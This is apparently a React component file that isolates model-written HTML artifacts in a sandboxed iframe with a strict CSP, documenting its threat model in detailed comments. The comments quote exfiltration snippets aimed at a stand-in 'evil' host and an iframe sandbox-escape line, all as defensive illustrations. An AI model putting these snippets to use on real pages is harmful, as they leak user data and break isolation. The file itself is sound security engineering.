'use client';

/* THE HTML ARTIFACT FRAME — the ONLY place this app renders model-authored HTML.
 *
 * ══ THE IFRAME IS THE ENTIRE SECURITY BOUNDARY ══════════════════════════════════════════════════
 * There is no HTML sanitiser in this repo, deliberately: `admin/email_html.py` says it outright —
 * a regex scrub "cannot be a complete sanitiser, and pretending otherwise is how people end up
 * trusting one." So nothing here tries to clean the document. It is isolated instead.
 *
 * This is a DELIBERATE, NARROW EXCEPTION to SEC-019, which otherwise hard-blocks html/svg from ever
 * being served inline (storage/api_routes.py:157, livechat/api_routes.py, server.py cover art, and
 * the client mirror in chatFiles.inlineRenderMode). The exception holds only while three things
 * stay true, and each is load-bearing:
 *   1. `sandbox="allow-scripts"` and NOTHING else — see the token list below;
 *   2. the document is rendered via `srcDoc`, so it never gets a URL of ours;
 *   3. NO app/workspace/user data is ever interpolated into the document. It is 100% authored by
 *      the model or by the page's author. Because nothing of ours is templated in, exfiltration of
 *      our data is structurally impossible rather than merely blocked.
 * If you are about to add a fourth thing the frame can do, you are re-opening SEC-019.
 *
 * ══ WHY NOT `allow-same-origin` — the fatal pair ════════════════════════════════════════════════
 * `allow-scripts` + `allow-same-origin` TOGETHER give the frame our real origin AND script. It
 * could then read every `atmos_*` localStorage key, call our authenticated APIs with the session
 * cookie attached (create/delete pages, change roles, invite people), read the whole parent React
 * tree — and the classic escape: `parent.document.querySelector('iframe').removeAttribute(
 * 'sandbox')` then reload. The HttpOnly session cookie is the only reason that is not instant
 * session theft. NEVER grant them together. Granting `allow-same-origin` alone is also pointless
 * here (no script) and would still expose our origin, so: `allow-scripts`, alone, forever.
 *
 * Also never granted, each for a concrete reason:
 *   allow-popups / allow-popups-to-escape-sandbox — the popup is UNSANDBOXED; it defeats everything
 *   allow-top-navigation*                          — drive-by redirect to a phishing clone of the app
 *   allow-downloads                                — drive-by file download from our own UI
 *   allow-modals                                   — dialog spoofing over our chrome
 *   allow-forms                                    — moot under `form-action 'none'`, pure added surface
 *   allow-pointer-lock / allow-presentation        — UI-redress aids
 * ACCEPTED CONSEQUENCE: links inside an artifact are inert, and a form cannot submit. That is the
 * price of the boundary, not a bug to fix later with a bridge.
 *
 * ══ WHAT THE CSP CLOSES THAT THE SANDBOX DOES NOT ═══════════════════════════════════════════════
 * The sandbox gives an opaque origin (no cookies, no storage, no parent DOM, no same-origin fetch).
 * It does NOT stop the document reaching OUT. The CSP does:
 *   default-src 'none'   fetch / XHR / WebSocket / EventSource / sendBeacon all blocked
 *   img-src data:        no pixel exfil — `<img src="https://evil/?stolen">` is blocked. Do NOT
 *                        widen this to `https:`; the admin email preview's comment claiming its
 *                        policy "blocks every outbound request" is wrong for exactly this reason.
 *   style-src/script-src 'unsafe-inline'   the artifact's OWN <style>/<script> run; no external
 *                        src/href/@import can load, because no host is allowed
 *   form-action 'none'   blocks a credential-harvest POST (it does NOT fall back to default-src)
 *   base-uri 'none'      no <base> hijack of relative URLs
 *   webrtc 'block'       a data channel is not covered by connect-src on most engines
 *   frame-src/child-src/object-src/worker-src/manifest-src 'none' — spelled out rather than trusted
 *                        to fall back, the same lesson `form-action` teaches
 * RESIDUAL, and written down rather than pretended away: `<link rel=dns-prefetch>` can leak a
 * hostname (very low bandwidth), and SELF-NAVIGATION (`location = 'https://evil/?'+x`) has no CSP
 * fetch directive of its own — it is closed by the PARENT page's `frame-src 'self' blob: data:`
 * in next.config.mjs. Do not weaken that directive; it is doing security work from a distance.
 *
 * ══ THE BRIDGE IS RESIZE-ONLY, ON PURPOSE ═══════════════════════════════════════════════════════
 * The deleted §0v widget had a `sendPrompt` bridge letting a widget inject a chat turn. An artifact
 * is PERSISTED and shared, so its author is not necessarily its viewer: that bridge would let A
 * silently speak as B. There is no prompt bridge here and there must not be one.
 * `e.origin` is NOT authentication — every opaque-origin frame reports `"null"`, including a second
 * artifact on the same page. `e.source === frame.contentWindow` is the only real check.
 */

import { useCallback, useEffect, useMemo, useRef, useState } from 'react';

const CSP = [
  "default-src 'none'",
  "img-src data:",
  "style-src 'unsafe-inline'",
  "font-src data:",
  "script-src 'unsafe-inline'",
  "form-action 'none'",
  "base-uri 'none'",
  "frame-src 'none'",
  "child-src 'none'",
  "object-src 'none'",
  "worker-src 'none'",
  "manifest-src 'none'",
  "webrtc 'block'",
].join('; ');

/* Height is reported by the document itself, so an artifact is as tall as it needs to be — but it
   is capped on BOTH sides (here and in the style below): a runaway or hostile document must not be
   able to push the rest of the UI off the screen. */
export const ARTIFACT_MIN_H = 160;
export const ARTIFACT_MAX_H = 1400;

const REPORTER = `<script>(function(){
  var last = 0;
  function report(){
    try {
      var d = document.documentElement, b = document.body;
      var h = Math.max(d ? d.scrollHeight : 0, b ? b.scrollHeight : 0, d ? d.offsetHeight : 0);
      h = Math.max(${ARTIFACT_MIN_H}, Math.min(${ARTIFACT_MAX_H}, h + 2));
      if (Math.abs(h - last) < 8) return;
      last = h;
      parent.postMessage({ __atmosArtifact: 1, height: h }, '*');
    } catch (e) {}
  }
  // The first report fires before webfonts/images settle and before a script-built layout exists,
  // so re-measure on a short ladder as well as on resize — the same remount/late-layout problem the
  // old widget frame documented (a chart laid out AFTER its first report rendered clipped).
  addEventListener('load', report);
  addEventListener('resize', report);
  if (window.ResizeObserver && document.body) { try { new ResizeObserver(report).observe(document.body); } catch (e) {} }
  [0, 150, 500, 1200].forEach(function(t){ setTimeout(report, t); });
})();</script>`;

/* Inject our policy INTO the document. The artifact is a complete `<!doctype html>` file, so it
   cannot be nested inside a wrapper — the CSP meta has to be placed in its own <head>, before any
   content it must govern. Three shapes are handled because a model does not reliably produce the
   same one twice; the last is the safety net for a fragment. */
function withReporter(doc) {
  // before </body> when there is one, else appended — either way it is the LAST script to run
  const m = doc.match(/<\/body\s*>/i);
  return m ? doc.slice(0, m.index) + REPORTER + doc.slice(m.index) : doc + REPORTER;
}

export function buildArtifactSrcDoc(html) {
  const doc = String(html || '');
  const meta = `<meta http-equiv="Content-Security-Policy" content="${CSP}">`;
  const headOpen = doc.match(/<head[^>]*>/i);
  if (headOpen) {
    const at = headOpen.index + headOpen[0].length;
    return withReporter(doc.slice(0, at) + meta + doc.slice(at));
  }
  const htmlOpen = doc.match(/<html[^>]*>/i);
  if (htmlOpen) {
    const at = htmlOpen.index + htmlOpen[0].length;
    return withReporter(doc.slice(0, at) + `<head>${meta}</head>` + doc.slice(at));
  }
  // a fragment, not a document — give it a skeleton so the CSP still governs it
  return `<!doctype html><html><head>${meta}</head><body>${doc}${REPORTER}</body></html>`;
}

/**
 * Render one artifact.
 *
 * `interactive={false}` renders a static poster with a Run button instead of executing on mount.
 * That is the default on a PERSISTED page, where the person opening it is often not the person who
 * wrote it: nothing should start running because you clicked a page in a list, and a busy-loop in
 * a shared document would otherwise freeze every viewer's tab (a srcdoc frame shares the parent's
 * process). In the chat the author has just asked for it, so it runs immediately.
 */
export default function HtmlArtifactFrame({
  html,
  title = 'Preview',
  autoRun = true,
  height = 0,
  minHeight = 320,
  className = '',
}) {
  const ref = useRef(null);
  const [running, setRunning] = useState(!!autoRun);
  const [h, setH] = useState(height || minHeight);
  const srcDoc = useMemo(() => (running && html ? buildArtifactSrcDoc(html) : ''), [running, html]);

  const onMessage = useCallback((e) => {
    // `e.origin` is "null" for EVERY opaque-origin frame — including another artifact on this same
    // page — so it can never identify the sender. Identity is `e.source`.
    const win = ref.current && ref.current.contentWindow;
    if (!win || e.source !== win) return;
    const d = e.data;
    if (!d || d.__atmosArtifact !== 1) return;
    const next = Number(d.height);
    if (!Number.isFinite(next)) return;
    setH(Math.max(ARTIFACT_MIN_H, Math.min(ARTIFACT_MAX_H, next)));
  }, []);

  useEffect(() => {
    if (!running) return undefined;
    window.addEventListener('message', onMessage);
    return () => window.removeEventListener('message', onMessage);
  }, [running, onMessage]);

  if (!html) {
    return <div className={`hart hart--empty ${className}`}>This document is no longer available.</div>;
  }

  if (!running) {
    return (
      <div className={`hart hart--poster ${className}`} style={{ minHeight }}>
        <div className="hart-poster-in">
          <div className="hart-poster-title">{title}</div>
          <div className="hart-poster-sub">
            An interactive HTML document. It runs isolated — it cannot read this page, your account
            or your data.
          </div>
          <button type="button" className="hart-run" onClick={() => setRunning(true)}>
            Run preview
          </button>
        </div>
      </div>
    );
  }

  return (
    <div className={`hart ${className}`}>
      <iframe
        ref={ref}
        className="hart-frame"
        style={{ height: h }}
        title={title}
        /* THE boundary. Adding any second token here needs the reasoning at the top of this file. */
        sandbox="allow-scripts"
        /* zero every Permissions-Policy feature (camera, mic, geolocation, payment…) */
        allow=""
        referrerPolicy="no-referrer"
        srcDoc={srcDoc}
      />
    </div>
  );
}
